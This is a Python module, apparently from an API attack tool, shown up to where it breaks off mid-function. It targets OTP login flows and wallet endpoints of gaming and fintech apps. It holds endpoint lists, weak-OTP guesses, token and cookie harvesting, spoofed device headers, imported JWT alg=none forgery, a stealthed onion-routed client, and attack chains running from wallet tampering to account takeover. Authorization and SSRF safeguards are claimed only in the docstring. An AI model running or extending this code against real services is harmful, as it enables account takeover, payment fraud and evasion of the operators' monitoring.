"""KavachScan Pro Max - v5.9.0 direct API/OTP auth + 16-check practical live PoC runner.

v5.9.0 adds smart auth-route discovery (APK/Web `extracted_routes` first),
+91 / country-code / nested `data` payload variants, a guest/device-id session
fallback, per-route HTTP diagnostics and signature-header hints, and an
auth-readiness / JWT-claims / playbook intelligence layer.

Every active probe is:
  * explicitly authorized (authorized_test_account=True enforced by the API layer),
  * restricted to public HTTP(S) origins (SSRF guard),
  * static-HTML-200 filtered so marketing pages never look like APIs,
  * bounded in probe count and concurrency,
  * token-masked in every stored/report artifact.
"""

from __future__ import annotations

import asyncio
import base64
import copy
import json
import re
import secrets
import time
from datetime import datetime
from urllib.parse import urlencode, urlparse

import httpx
from scanner.onion_privacy_router import (
    create_stealthed_async_client,
    note_sms_direct_fallback,
)

from scanner.auth_session_intel import (
    build_auth_playbook,
    build_auth_readiness,
    build_auth_timeline,
    build_device_templates,
    build_signature_hint_library,
)
from scanner.api_tamper_verifier import (
    MAX_PROBE_BODY,
    _body_json,
    _coerce_number,
    _confirms_tampered_amount,
    _craft_alg_none,
    _craft_bad_signature,
    _detect_amount_key,
    _extract_balance,
    _headers,
    _is_noise_host,
    _is_static_html_without_mutation,
    _read_balance,
    _redact_text,
    _regex_balance,
    _replace_money_fields,
    build_auto_fill_tamper_config,
    mask_token,
)
from scanner.web_auditor import is_public_target, normalize_url

# ---------------------------------------------------------------------------
# Candidate routes / fields
# ---------------------------------------------------------------------------
_APP_CLIENT_VERSION = "7.1.0"

SMS_OTP_PATHS = (
    "/api/send-otp",
    "/api/otp/send",
    "/api/v1/auth/send-otp",
    "/api/v2/account/sms",
    "/api/v2/auth/send-otp",
    "/api/user/sendCode",
    "/api/sms/send",
    "/v1/login/otp",
    "/v2/login",
    "/api/auth/guest-login",
    "/api/v2/guest",
    # v6.1.0 - Indian gaming / fintech OTP gateways.
    "/v2/account/sms",
    "/v2/auth/send-otp",
    "/api/v1/user/sendOtp",
    "/api/auth/otp",
    "/api/login/mobile",
    "/v2/account/login",
)
LOGIN_PATHS = (
    "/api/login",
    "/api/verify-otp",
    "/api/v1/login",
    "/api/user/login",
    "/api/auth/login",
    "/api/user/loginByCode",
    "/v1/auth/token",
    "/v2/login",
    "/api/v2/auth/login",
    "/api/v2/account/login",
    "/api/auth/guest-login",
    "/api/v2/guest",
    # v6.1.0 - gaming / fintech account + guest endpoints.
    "/v2/account/login",
    "/v2/account/guest",
    "/v2/account/sms",
    "/api/v1/user/sendOtp",
    "/api/user/sendCode",
    "/api/auth/otp",
    "/api/login/mobile",
)
GUEST_PATHS = (
    "/api/auth/guest",
    "/api/auth/guest-login",
    "/api/v1/guest/login",
    "/api/v2/account/guest",
    "/api/v2/guest",
    "/api/user/guestLogin",
    "/api/guest/login",
    "/api/v1/guest",
    # v6.1.0 - nested gaming/fintech device-init routes.
    "/v2/account/guest",
    "/v2/account/login",
    "/v2/auth/guest",
    "/v2/device/init",
)
AUTH_ROUTE_KEYWORDS = (
    "otp", "sms", "code", "verify", "login", "signin", "auth",
    "account", "guest", "device", "v2",
)
GUEST_ROUTE_KEYWORDS = (
    "guest", "device", "visitor", "anonymous", "tourist", "init",
)
PROFILE_PATHS = (
    "/api/user/info",
    "/api/wallet/balance",
    "/v2/purchase",
    "/api/wallet",
    "/api/balance",
    "/api/v1/wallet/balance",
    "/api/user/profile",
    "/api/profile",
    "/profile",
)
OTP_FIELDS = (
    "otp",
    "otp_code",
    "code",
    "verify_code",
    "verification_code",
    "sms_code",
    "smscode",
)
TOKEN_KEYS = (
    "access_token",
    "accessToken",
    "auth_token",
    "id_token",
    "session_id",
    "sessionId",
    "session_token",
    "jwt",
    "token",
)
SENSITIVE_KEYS = (
    "balance",
    "wallet",
    "coins",
    "credits",
    "token",
    "user",
    "user_id",
    "uid",
    "phone",
    "mobile",
    "email",
    "name",
    "profile",
    "account",
)
WEAK_OTPS = ("0000", "1234", "123456")
RATE_LIMIT_MARKERS = (
    "too many",
    "rate limit",
    "ratelimit",
    "try again later",
    "temporarily blocked",
    "account locked",
    "locked",
    "slow down",
    "wait ",
)
REPLAY_GUARD_MARKERS = (
    "duplicate",
    "already",
    "replay",
    "idempotent",
    "processed",
    "重复",
    "already processed",
)

PRACTICAL_CHECK_TYPES = (
    "wallet_amount_tamper",
    "negative_amount_tamper",
    "float_precision_tamper",
    "race_condition_burst",
    "webhook_signature_spoof",
    "http_param_pollution",
    "mass_assignment_admin",
    "idor_user_swap",
    "otp_response_leak",
    "otp_weak_backdoor",
    "otp_rate_limit",
    "jwt_alg_none_tamper",
    "refresh_token_reuse",
    "cors_credential_leak",
    "sensitive_file_exposure",
    "unauth_replay",
)


# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------
def _origin(url: str) -> str:
    parsed = urlparse(normalize_url(url) if url else "")
    if not parsed.scheme or not parsed.netloc:
        return ""
    return f"{parsed.scheme}://{parsed.netloc}"


def _assert_public(url: str, label: str = "target_url") -> str:
    normalized = normalize_url((url or "").strip())
    if not normalized:
        raise ValueError(f"{label} is required")
    parsed = urlparse(normalized)
    host = (parsed.hostname or "").lower().rstrip(".")
    if not host:
        raise ValueError(f"{label} has an invalid hostname")
    if _is_noise_host(host):
        raise ValueError(f"{label} is an SDK/CDN noise host and is filtered")
    allowed, _resolved, reason = is_public_target(normalized)
    if not allowed:
        raise ValueError(f"{label} blocked: {reason}")
    return normalized


def _endpoint_urls(target: str, paths: tuple[str, ...], explicit: str = "") -> list[str]:
    urls: list[str] = []
    if explicit.strip():
        urls.append(normalize_url(explicit.strip()))
    origin = _origin(target)
    parsed = urlparse(normalize_url(target))
    if parsed.path and parsed.path not in ("", "/"):
        urls.append(f"{origin}{parsed.path}")
    for path in paths:
        urls.append(f"{origin}{path}")
    out: list[str] = []
    seen: set[str] = set()
    for url in urls:
        key = url.rstrip("/")
        if key and key not in seen:
            seen.add(key)
            out.append(url)
    return out


def _mask_phone(phone: str) -> str:
    digits = re.sub(r"\D", "", phone or "")
    if len(digits) < 6:
        return "***"
    return f"{digits[:2]}****{digits[-2:]}"


def _digits(phone: str) -> str:
    return re.sub(r"\D", "", phone or "")


def _json_like_attempt(attempt: dict) -> bool:
    return bool(attempt.get("json") is not None and not attempt.get("static_html"))


def _ok_attempt(attempt: dict) -> bool:
    status = int(attempt.get("status") or 0)
    return _json_like_attempt(attempt) and 200 <= status < 300


def _success_markers(obj) -> bool:
    if not isinstance(obj, dict):
        return False
    for key in ("success", "ok", "verified", "authenticated"):
        if obj.get(key) is True:
            return True
    for key in ("code", "status", "errno", "retcode"):
        value = obj.get(key)
        if isinstance(value, (int, str)) and str(value).lower() in (
            "0", "1", "200", "true", "ok", "success",
        ):
            return True
    message = str(obj.get("msg") or obj.get("message") or obj.get("error") or "").lower()
    return any(word in message for word in ("success", "logged in", "login ok", "verified", "credited"))


def _has_sensitive_payload(obj, depth: int = 0) -> bool:
    if depth > 5 or obj is None:
        return False
    if isinstance(obj, dict):
        for key, value in obj.items():
            low = str(key).lower()
            if any(marker == low or marker in low for marker in SENSITIVE_KEYS):
                if not isinstance(value, (dict, list)) or value:
                    return True
            if _has_sensitive_payload(value, depth + 1):
                return True
        return False
    if isinstance(obj, list):
        return any(_has_sensitive_payload(item, depth + 1) for item in obj[:20])
    return False


def _find_otp(obj, depth: int = 0):
    if depth > 5 or obj is None:
        return None
    if isinstance(obj, dict):
        lowered = {str(k).lower(): (k, v) for k, v in obj.items()}
        for field in OTP_FIELDS:
            if field not in lowered:
                continue
            _real_key, value = lowered[field]
            if _otp_value_ok(value):
                return field, str(value).strip()
        for value in obj.values():
            found = _find_otp(value, depth + 1)
            if found:
                return found
    elif isinstance(obj, list):
        for item in obj[:30]:
            found = _find_otp(item, depth + 1)
            if found:
                return found
    return None


def _otp_value_ok(value) -> bool:
    if isinstance(value, bool) or value is None:
        return False
    if isinstance(value, (int, float)):
        text = str(int(value)) if float(value).is_integer() else str(value)
    else:
        text = str(value).strip()
    if len(text) < 4 or len(text) > 10:
        return False
    if text.lower() in ("true", "false", "null", "none", "ok", "success"):
        return False
    if text.isdigit():
        return text not in ("0", "1", "200", "201", "400", "401", "403", "404", "422", "500")
    return bool(re.fullmatch(r"[A-Za-z0-9]{4,10}", text)) and any(ch.isdigit() for ch in text)


def _find_otp_in_text(text: str):
    match = re.search(
        r'(?i)["\']?(otp|otp_code|sms_code|verify_code|verification_code)["\']?\s*[:=]\s*["\']?([A-Za-z0-9]{4,10})',
        text or "",
    )
    if match and _otp_value_ok(match.group(2)):
        return match.group(1).lower(), match.group(2)
    return None


def _extract_token(obj, depth: int = 0):
    if depth > 6 or obj is None:
        return ""
    if isinstance(obj, dict):
        lowered = {str(k): v for k, v in obj.items()}
        for key in TOKEN_KEYS:
            value = lowered.get(key)
            if isinstance(value, str) and len(value.strip()) >= 8:
                return value.strip()
        for lowered_key, value in lowered.items():
            if lowered_key.lower() in {k.lower() for k in TOKEN_KEYS}:
                if isinstance(value, str) and len(value.strip()) >= 8:
                    return value.strip()
        for value in obj.values():
            found = _extract_token(value, depth + 1)
            if found:
                return found
    elif isinstance(obj, list):
        for item in obj[:20]:
            found = _extract_token(item, depth + 1)
            if found:
                return found
    elif isinstance(obj, str) and obj.count(".") == 2 and len(obj) > 30:
        # v5.9.0 - only accept a genuine JWT shape, never a URL / domain string.
        if _looks_like_jwt(obj):
            return obj
    return ""


def _looks_like_jwt(value: str) -> bool:
    parts = (value or "").split(".")
    if len(parts) != 3:
        return False
    header = parts[0]
    if not header.startswith("eyJ"):
        return False
    try:
        raw = base64.urlsafe_b64decode(header + "=" * (-len(header) % 4))
        data = json.loads(raw.decode("utf-8"))
    except Exception:
        return False
    return isinstance(data, dict) and bool(data.get("alg"))


def _token_from_response(resp: httpx.Response, body) -> tuple[str, str]:
    token = _extract_token(body)
    if token:
        return token, "json"
    for header in ("authorization", "x-auth-token", "x-access-token", "token"):
        value = (resp.headers.get(header) or "").strip()
        if value:
            return re.sub(r"(?i)^bearer\s+", "", value), f"header:{header}"
    cookies = []
    try:
        cookies = resp.headers.get_list("set-cookie")
    except Exception:
        raw_cookie = resp.headers.get("set-cookie") or ""
        cookies = [raw_cookie] if raw_cookie else []
    pairs = []
    for cookie in cookies:
        pair = cookie.split(";", 1)[0].strip()
        if pair and "=" in pair:
            name, value = pair.split("=", 1)
            if len(value) >= 8:
                pairs.append(f"{name.strip()}={value.strip()}")
    if pairs:
        return "; ".join(pairs), "set-cookie"
    return "", "none"


def _clean_token(raw: str) -> str:
    text = (raw or "").strip()
    return re.sub(r"(?i)^bearer\s+", "", text).strip()


def _mask_header_value(name: str, value: str) -> str:
    low = name.lower()
    if low in ("authorization", "token", "x-auth-token", "x-access-token"):
        return mask_token(value)
    if low == "cookie":
        return re.sub(
            r"=([^;]{8,})",
            lambda match: "=" + mask_token(match.group(1)),
            value,
        )
    return value


def _curl_request(method: str, url: str, headers: dict, body) -> str:
    parts = [f"curl -sS -X {(method or 'POST').upper()} '{url}'"]
    for key, value in (headers or {}).items():
        if str(key).lower() in ("content-length", "host"):
            continue
        parts.append(f"-H '{key}: {_mask_header_value(str(key), str(value))}'")
    if body is not None:
        if _body_is_form(body):
            parts.append(f"--data '{urlencode(_body_fields(body))}'")
        else:
            if isinstance(body, str):
                serialized = body
            else:
                try:
                    serialized = json.dumps(body, ensure_ascii=False)
                except Exception:
                    serialized = "{}"
            parts.append(f"--data '{serialized}'")
    return " \\\n  ".join(parts)


async def _post_attempt(
    client: httpx.AsyncClient,
    url: str,
    body: dict,
    headers: dict,
    sem: asyncio.Semaphore,
) -> dict:
    async with sem:
        started = time.perf_counter()
        is_form = _body_is_form(body)
        payload = _body_fields(body)
        send_headers = dict(headers or {})
        if is_form:
            # httpx sets the correct form content-type for data=dict.
            for key in list(send_headers):
                if str(key).lower() == "content-type":
                    send_headers.pop(key, None)
        resp = None
        last_exc: Exception | None = None
        # v5.9.0 retry resilience: one retry for pre-flight/transient failures.
        for attempt_index in range(2):
            try:
                resp = await client.post(
                    url,
                    json=None if is_form else payload,
                    data=payload if is_form else None,
                    headers=send_headers,
                )
                last_exc = None
                break
            except Exception as exc:
                last_exc = exc
                transient = type(exc).__name__ in (
                    "ConnectError",
                    "ConnectTimeout",
                    "ReadTimeout",
                    "WriteTimeout",
                    "PoolTimeout",
                    "RemoteProtocolError",
                )
                if attempt_index == 0 and transient:
                    await asyncio.sleep(0.25)
                    continue
                return {
                    "url": url,
                    "method": "POST",
                    "request_body": payload,
                    "request_encoding": "form" if is_form else "json",
                    "status": 0,
                    "error": type(exc).__name__,
                    "retry_attempted": attempt_index > 0,
                    "json": None,
                    "text": "",
                    "static_html": False,
                    "duration_ms": int((time.perf_counter() - started) * 1000),
                }
        if resp is None:
            return {
                "url": url,
                "method": "POST",
                "request_body": payload,
                "request_encoding": "form" if is_form else "json",
                "status": 0,
                "error": type(last_exc).__name__ if last_exc else "NoResponse",
                "json": None,
                "text": "",
                "static_html": False,
                "duration_ms": int((time.perf_counter() - started) * 1000),
            }
        static_html = _is_static_html_without_mutation(resp)
        data = None if static_html else _body_json(resp)
        return {
            "url": url,
            "method": "POST",
            "request_body": payload,
            "request_encoding": "form" if is_form else "json",
            "status": int(resp.status_code or 0),
            "content_type": (resp.headers.get("content-type") or "")[:80],
            "json": data,
            "text": _redact_text(resp.text, MAX_PROBE_BODY),
            "headers": {str(k): str(v) for k, v in resp.headers.items()},
            "static_html": static_html,
            "duration_ms": int((time.perf_counter() - started) * 1000),
        }


def _response_from_attempt(attempt: dict) -> httpx.Response:
    """Rebuild a lightweight response so token extraction can read headers."""
    return httpx.Response(
        int(attempt.get("status") or 0),
        headers=attempt.get("headers") or {},
        text=attempt.get("text") or "",
    )


def _attempt_summary(attempt: dict) -> dict:
    return {
        "url": attempt.get("url"),
        "status": attempt.get("status"),
        "json_like": _json_like_attempt(attempt),
        "static_html": attempt.get("static_html"),
        "error": attempt.get("error"),
    }


def _otp_leak_payload(attempt: dict):
    if not attempt or not _json_like_attempt(attempt):
        return None
    found = _find_otp(attempt.get("json"))
    if found:
        return found
    return _find_otp_in_text(attempt.get("text") or "")


def _base_headers(
    auth_token: str = "",
    authorized: bool = True,
    device_id: str = "",
    app_id: str = "",
    channel: str = "",
) -> dict:
    headers = _headers(auth_token, authorized=authorized)
    headers["X-Kavach-Practical-Lab"] = "authorized-live-poc"
    # v6.1.0 - mobile client fingerprint headers for /v2 and /api auth probes.
    device = (device_id or "").strip() or _default_device_id()
    stamp = str(int(time.time()))
    headers.update(
        {
            "X-Device-Id": device,
            "X-Platform": "android",
            "X-App-Version": _APP_CLIENT_VERSION,
            "X-Client-Version": _APP_CLIENT_VERSION,
            "Timestamp": stamp,
            "Nonce": secrets.token_hex(8),
        }
    )
    if (app_id or "").strip():
        headers["X-App-Id"] = app_id.strip()
        headers["App-Id"] = app_id.strip()
    if (channel or "").strip():
        headers["X-Channel"] = channel.strip()
        headers["Channel"] = channel.strip()
    return headers


def _synthesized_header_names(headers: dict) -> list[str]:
    wanted = (
        "X-Device-Id", "X-Platform", "X-App-Version", "X-App-Id",
        "X-Channel", "Timestamp", "Nonce",
    )
    return [name for name in wanted if name in headers]


def _form(fields: dict) -> dict:
    """Mark a probe body for application/x-www-form-urlencoded encoding."""
    payload = {"__form__": True}
    payload.update(fields)
    return payload


def _body_is_form(body) -> bool:
    return isinstance(body, dict) and bool(body.get("__form__"))


def _body_fields(body) -> dict:
    if not isinstance(body, dict):
        return {}
    return {k: v for k, v in body.items() if k != "__form__"}


def _explain(check: str, vulnerable: bool, hi: bool) -> str:
    protected_en = {
        "wallet_amount_tamper": "Server rejected or did not credit the tampered amount; before/after balance did not increase.",
        "negative_amount_tamper": "Server rejected the negative amount and no unexpected balance change was observed.",
        "float_precision_tamper": "Server rejected the micro-amount and no rounding/ledger overflow occurred.",
        "race_condition_burst": "Parallel duplicate requests were serialized or idempotent; balance did not multiply.",
        "webhook_signature_spoof": "Unsigned payment callbacks were rejected; no credit was applied without a valid signature.",
        "http_param_pollution": "Duplicate parameters and object-typed amounts were rejected by strict parsing.",
        "mass_assignment_admin": "Privilege and balance fields were ignored by the update schema.",
        "idor_user_swap": "Adjacent object ids were not readable; object-level authorization held.",
        "refresh_token_reuse": "The token was revoked after logout and could not be replayed.",
        "cors_credential_leak": "CORS did not reflect an untrusted Origin with credentials.",
        "sensitive_file_exposure": "No sensitive configuration or metadata files were exposed.",
        "otp_response_leak": "OTP was not exposed in the JSON response body.",
        "otp_weak_backdoor": "Default/backdoor OTPs were rejected by the live login endpoint.",
        "otp_rate_limit": "Rapid invalid OTP attempts triggered throttling or lockout.",
        "jwt_alg_none_tamper": "Forged alg=none and bad-signature tokens were rejected.",
        "unauth_replay": "Unauthenticated and duplicate replay requests were rejected or guarded.",
    }
    vulnerable_en = {
        "wallet_amount_tamper": "A client-supplied tampered amount was accepted and the test wallet balance increased.",
        "negative_amount_tamper": "A negative amount changed the test wallet balance, so debit validation can be bypassed.",
        "float_precision_tamper": "The micro-amount was accepted, exposing rounding or ledger precision abuse.",
        "race_condition_burst": "Parallel duplicate requests credited more than once, confirming a race-condition double-spend.",
        "webhook_signature_spoof": "An unsigned/forged payment callback was accepted and credited the wallet.",
        "http_param_pollution": "Duplicate parameters or object-typed amounts were accepted, enabling parser confusion.",
        "mass_assignment_admin": "The update endpoint persisted client-supplied role/VIP/balance fields.",
        "idor_user_swap": "An adjacent object id returned another account's data, confirming IDOR.",
        "refresh_token_reuse": "The old token still worked after logout, so sessions are not revoked server-side.",
        "cors_credential_leak": "An untrusted Origin was reflected with credentials, enabling cross-site credential theft.",
        "sensitive_file_exposure": "Sensitive configuration/metadata files were publicly readable.",
        "otp_response_leak": "The OTP was returned inside the API response, so anyone with the response can complete login.",
        "otp_weak_backdoor": "A default/backdoor OTP completed login on the authorized test account.",
        "otp_rate_limit": "No rate limit or lockout was observed after repeated invalid OTP attempts.",
        "jwt_alg_none_tamper": "A forged unsigned or bad-signature token was accepted by the protected endpoint.",
        "unauth_replay": "The endpoint accepted an unauthenticated request and/or credited a duplicate replay.",
    }
    protected_hi = {
        "wallet_amount_tamper": "Server ne tampered amount reject kiya ya credit nahi kiya; before/after balance nahi badha.",
        "negative_amount_tamper": "Server ne negative amount reject kiya aur balance me koi unexpected change nahi hua.",
        "float_precision_tamper": "Server ne micro-amount reject kiya; rounding/ledger overflow nahi hua.",
        "race_condition_burst": "Parallel duplicate requests serialize ya idempotent the; balance multiply nahi hua.",
        "webhook_signature_spoof": "Bina signature wale payment callbacks reject hue; credit nahi mila.",
        "http_param_pollution": "Duplicate parameters aur object-typed amount strict parsing se reject hue.",
        "mass_assignment_admin": "Update schema ne role/VIP/balance fields ignore kiye.",
        "idor_user_swap": "Adjacent object ids readable nahi the; object-level authorization safe raha.",
        "refresh_token_reuse": "Logout ke baad token revoke ho gaya aur replay nahi chala.",
        "cors_credential_leak": "CORS ne untrusted Origin ko credentials ke saath reflect nahi kiya.",
        "sensitive_file_exposure": "Koi sensitive config ya metadata file public nahi mili.",
        "otp_response_leak": "OTP JSON response body me expose nahi hua.",
        "otp_weak_backdoor": "Default/backdoor OTP live login endpoint par reject hue.",
        "otp_rate_limit": "Rapid invalid OTP attempts par throttling ya lockout trigger hua.",
        "jwt_alg_none_tamper": "Forged alg=none aur bad-signature tokens reject hue.",
        "unauth_replay": "Unauthenticated aur duplicate replay requests reject ya guarded the.",
    }
    vulnerable_hi = {
        "wallet_amount_tamper": "Client se aaya tampered amount accept hua aur test wallet balance badh gaya.",
        "negative_amount_tamper": "Negative amount se test wallet balance badla, matlab debit validation bypass ho sakta hai.",
        "float_precision_tamper": "Micro-amount accept hua, jisse rounding ya ledger precision abuse possible hai.",
        "race_condition_burst": "Parallel duplicate requests se ek se zyada credit hua — race-condition double-spend confirm.",
        "webhook_signature_spoof": "Unsigned/forged payment callback accept hua aur wallet credit ho gaya.",
        "http_param_pollution": "Duplicate parameters ya object-typed amount accept hue, parser confusion possible.",
        "mass_assignment_admin": "Update endpoint ne client ke role/VIP/balance fields persist kar diye.",
        "idor_user_swap": "Adjacent object id ne doosre account ka data diya — IDOR confirm.",
        "refresh_token_reuse": "Logout ke baad bhi purana token chala, matlab session revoke nahi hota.",
        "cors_credential_leak": "Untrusted Origin credentials ke saath reflect hua, cross-site credential theft possible.",
        "sensitive_file_exposure": "Sensitive config/metadata files public readable the.",
        "otp_response_leak": "OTP API response me return hua, jisse response dekhne wala login complete kar sakta hai.",
        "otp_weak_backdoor": "Default/backdoor OTP se authorized test account par login ho gaya.",
        "otp_rate_limit": "Repeated invalid OTP ke baad bhi rate limit ya lockout nahi mila.",
        "jwt_alg_none_tamper": "Forged unsigned ya bad-signature token protected endpoint par accept hua.",
        "unauth_replay": "Endpoint ne unauthenticated request accept ki aur/ya duplicate replay credit kiya.",
    }
    source = vulnerable_hi if hi else vulnerable_en
    fallback = protected_hi if hi else protected_en
    return source.get(check) if vulnerable else fallback.get(check, "")


ATTACK_CHAINS: dict[str, dict[str, str]] = {
    "wallet_amount_tamper": {
        "en": "Client-controlled amount -> wallet credit -> unlimited balance inflation -> payout / refund abuse",
        "hi": "Client ka bheja amount -> wallet credit -> balance inflation -> payout/refund abuse",
        "next": "race_condition_burst",
    },
    "negative_amount_tamper": {
        "en": "Negative amount -> debit validation bypass -> balance manipulation -> ledger corruption",
        "hi": "Negative amount -> debit validation bypass -> balance manipulation -> ledger corruption",
        "next": "float_precision_tamper",
    },
    "float_precision_tamper": {
        "en": "Micro-amount rounding -> ledger precision drift -> repeated micro-credits -> balance inflation",
        "hi": "Micro-amount rounding -> ledger precision drift -> repeated micro-credits -> balance inflation",
        "next": "wallet_amount_tamper",
    },
    "race_condition_burst": {
        "en": "Parallel duplicate requests -> non-atomic ledger write -> multiple credits from one payment",
        "hi": "Parallel duplicate requests -> non-atomic ledger write -> ek payment se multiple credits",
        "next": "unauth_replay",
    },
    "webhook_signature_spoof": {
        "en": "Unsigned/forged webhook -> fake payment.captured -> direct wallet credit -> payment fraud",
        "hi": "Bina signature webhook -> fake payment.captured -> direct wallet credit -> payment fraud",
        "next": "http_param_pollution",
    },
    "http_param_pollution": {
        "en": "Duplicate/typed parameters -> parser confusion -> server trusts a different amount -> credit abuse",
        "hi": "Duplicate/typed parameters -> parser confusion -> server doosra amount trust karta hai -> credit abuse",
        "next": "mass_assignment_admin",
    },
    "mass_assignment_admin": {
        "en": "role=admin / is_vip=true in profile update -> privilege escalation -> admin API access",
        "hi": "Profile update me role=admin/is_vip=true -> privilege escalation -> admin API access",
        "next": "idor_user_swap",
    },
    "idor_user_swap": {
        "en": "Adjacent user_id -> broken object authorization -> PII/wallet data of other users",
        "hi": "Adjacent user_id -> broken object authorization -> doosre users ka PII/wallet data",
        "next": "jwt_alg_none_tamper",
    },
    "otp_response_leak": {
        "en": "OTP in API response -> attacker reads OTP -> victim account takeover",
        "hi": "API response me OTP -> attacker OTP padh leta hai -> victim account takeover",
        "next": "otp_weak_backdoor",
    },
    "otp_weak_backdoor": {
        "en": "Default OTP (0000/1234/123456) -> authorized test login -> account takeover",
        "hi": "Default OTP (0000/1234/123456) -> authorized test login -> account takeover",
        "next": "otp_rate_limit",
    },
    "otp_rate_limit": {
        "en": "No OTP lockout -> unlimited brute force -> OTP guessing -> account takeover",
        "hi": "OTP lockout nahi -> unlimited brute force -> OTP guessing -> account takeover",
        "next": "refresh_token_reuse",
    },
    "jwt_alg_none_tamper": {
        "en": "alg=none / bad signature accepted -> forged token -> any user or admin identity",
        "hi": "alg=none / bad signature accept -> forged token -> koi bhi user ya admin identity",
        "next": "refresh_token_reuse",
    },
    "refresh_token_reuse": {
        "en": "Token valid after logout -> stolen token replay -> persistent session hijacking",
        "hi": "Logout ke baad token valid -> stolen token replay -> persistent session hijacking",
        "next": "cors_credential_leak",
    },
    "cors_credential_leak": {
        "en": "Origin reflection with credentials -> cross-site API calls -> victim session/token theft",
        "hi": "Origin reflection with credentials -> cross-site API calls -> victim session/token theft",
        "next": "sensitive_file_exposure",
    },
    "sensitive_file_exposure": {
        "en": "Public .env/.git/config -> DB and signing secrets -> backend compromise -> full data access",
        "hi": "Public .env/.git/config -> DB aur signing secrets -> backend compromise -> full data access",
        "next": "webhook_signature_spoof",
    },
    "unauth_replay": {
        "en": "No auth + duplicate submit -> unauthorized mutation + double credit -> financial loss",
        "hi": "Bina auth + duplicate submit -> unauthorized mutation + double credit -> financial loss",
        "next": "idor_user_swap",
    },
}


CHECK_TITLES: dict[str, str] = {
    "wallet_amount_tamper": "Wallet amount tamper (₹10 → ₹500)",
    "negative_amount_tamper": "Negative amount tamper",
    "float_precision_tamper": "Float precision tamper",
    "race_condition_burst": "Race-condition double credit",
    "webhook_signature_spoof": "Unsigned payment webhook spoof",
    "http_param_pollution": "HTTP parameter pollution",
    "mass_assignment_admin": "Mass assignment to admin",
    "idor_user_swap": "IDOR user_id swap",
    "otp_response_leak": "OTP response leak",
    "otp_weak_backdoor": "Weak OTP backdoor",
    "otp_rate_limit": "OTP brute-force / no lockout",
    "jwt_alg_none_tamper": "JWT alg=none / bad signature",
    "refresh_token_reuse": "Refresh token reuse after logout",
    "cors_credential_leak": "CORS credential reflection",
    "sensitive_file_exposure": "Sensitive file exposure",
    "unauth_replay": "Unauthenticated + replay mutation",
}


def synthesize_attack_chains(checks: list[dict] | None = None, limit: int = 8) -> dict:
    """Join live vulnerable checks into multi-step business attack chains.

    Each chain starts from a proven vulnerable check and follows the
    realistic escalation links (amount -> race -> webhook -> authz ...).
    """
    items = [c for c in (checks or []) if isinstance(c, dict)]
    by_type = {str(c.get("check_type")): c for c in items}
    vulnerable = [c for c in items if c.get("vulnerable") is True]
    chains: list[dict] = []
    seen: set[tuple[str, ...]] = set()
    for item in vulnerable:
        start = str(item.get("check_type") or "")
        if not start:
            continue
        path = [start]
        cursor = start
        while len(path) < 6:
            nxt = (ATTACK_CHAINS.get(cursor) or {}).get("next", "")
            if not nxt or nxt in path:
                break
            path.append(nxt)
            cursor = nxt
        key = tuple(path)
        if key in seen:
            continue
        seen.add(key)
        steps = []
        for step in path:
            entry = by_type.get(step) or {}
            steps.append(
                {
                    "check_type": step,
                    "title": CHECK_TITLES.get(step, step),
                    "status": "VULNERABLE" if entry.get("vulnerable") is True else "TESTED",
                    "http_status": entry.get("http_status"),
                    "endpoint": entry.get("endpoint") or "",
                }
            )
        chains.append(
            {
                "id": f"CHAIN-{len(chains) + 1:02d}",
                "entry_check": start,
                "entry_title": CHECK_TITLES.get(start, start),
                "severity": "CRITICAL" if start in (
                    "wallet_amount_tamper",
                    "webhook_signature_spoof",
                    "mass_assignment_admin",
                    "jwt_alg_none_tamper",
                ) else "HIGH",
                "steps": steps,
                "impact_en": (ATTACK_CHAINS.get(start) or {}).get("en", ""),
                "impact_hi": (ATTACK_CHAINS.get(start) or {}).get("hi", ""),
            }
        )
        if len(chains) >= limit:
            break
    return {
        "total_vulnerable": len(vulnerable),
        "total_chains": len(chains),
        "chains": chains,
        "tested_checks": [c.get("check_type") for c in items],
    }


def _check_result(
    check_type: str,
    *,
    vulnerable: bool,
    http_status: int = 0,
    endpoint: str = "",
    method: str = "POST",
    before_balance=None,
    after_balance=None,
    diff_balance=None,
    raw_request_curl: str = "",
    raw_response_json: str = "",
    extra: dict | None = None,
) -> dict:
    result = {
        "ok": True,
        "check_type": check_type,
        "vulnerable": bool(vulnerable),
        "protected": not bool(vulnerable),
        "verdict": "VULNERABLE" if vulnerable else "PROTECTED",
        "badge": "VULNERABLE" if vulnerable else "PROTECTED",
        "http_status": int(http_status or 0),
        "endpoint": endpoint,
        "method": (method or "POST").upper(),
        "before_balance": before_balance,
        "after_balance": after_balance,
        "balance_diff": diff_balance,
        "raw_request_curl": raw_request_curl,
        "raw_response_json": raw_response_json,
        "explanation_en": _explain(check_type, vulnerable, False),
        "explanation_hi": _explain(check_type, vulnerable, True),
        "attack_chain_en": (ATTACK_CHAINS.get(check_type) or {}).get("en", ""),
        "attack_chain_hi": (ATTACK_CHAINS.get(check_type) or {}).get("hi", ""),
        "next_check": (ATTACK_CHAINS.get(check_type) or {}).get("next", ""),
        "executed_at": datetime.utcnow().isoformat(),
        "safety": {
            "authorized_test_account_required": True,
            "static_html_200_rejected": True,
            "raw_token_stored": False,
        },
    }
    if extra:
        result.update(extra)
    return result


def _phone_variants(phone: str) -> dict:
    """Normalize an authorized test phone into raw, +91 and country-code forms."""
    digits = _digits(phone)
    if not digits:
        return {
            "digits": "",
            "e164": "",
            "cc_digits": "",
            "country_code": "+91",
            "area_code": "91",
        }
    if digits.startswith("91") and len(digits) > 10:
        national = digits[2:][-10:]
        cc_digits = "91" + national
    elif len(digits) > 10:
        national = digits[-10:]
        cc_digits = "91" + national
    else:
        national = digits[-10:] if len(digits) >= 10 else digits
        cc_digits = "91" + national
    return {
        "digits": national,
        "e164": "+" + cc_digits,
        "cc_digits": cc_digits,
        "country_code": "+91",
        "area_code": "91",
    }


def _unique_payloads(payloads: list[dict]) -> list[dict]:
    out: list[dict] = []
    seen: set[str] = set()
    for payload in payloads:
        key = json.dumps(payload, sort_keys=True, ensure_ascii=False)
        if key in seen:
            continue
        seen.add(key)
        out.append(payload)
    return out


def _otp_bodies(phone: str) -> list[dict]:
    """Flat + country-code + nested OTP request variants."""
    v = _phone_variants(phone)
    digits, e164, cc_digits = v["digits"], v["e164"], v["cc_digits"]
    cc, area = v["country_code"], v["area_code"]
    flat = [
        {"phone": digits},
        {"phone": e164, "country_code": cc},
        {"mobile": digits, "country_code": cc},
        {"mobile": e164, "area_code": area},
        {"account": digits},
        {"phone": cc_digits, "area_code": area},
        {"phone": digits, "country_code": area, "area_code": area},
    ]
    nested = [
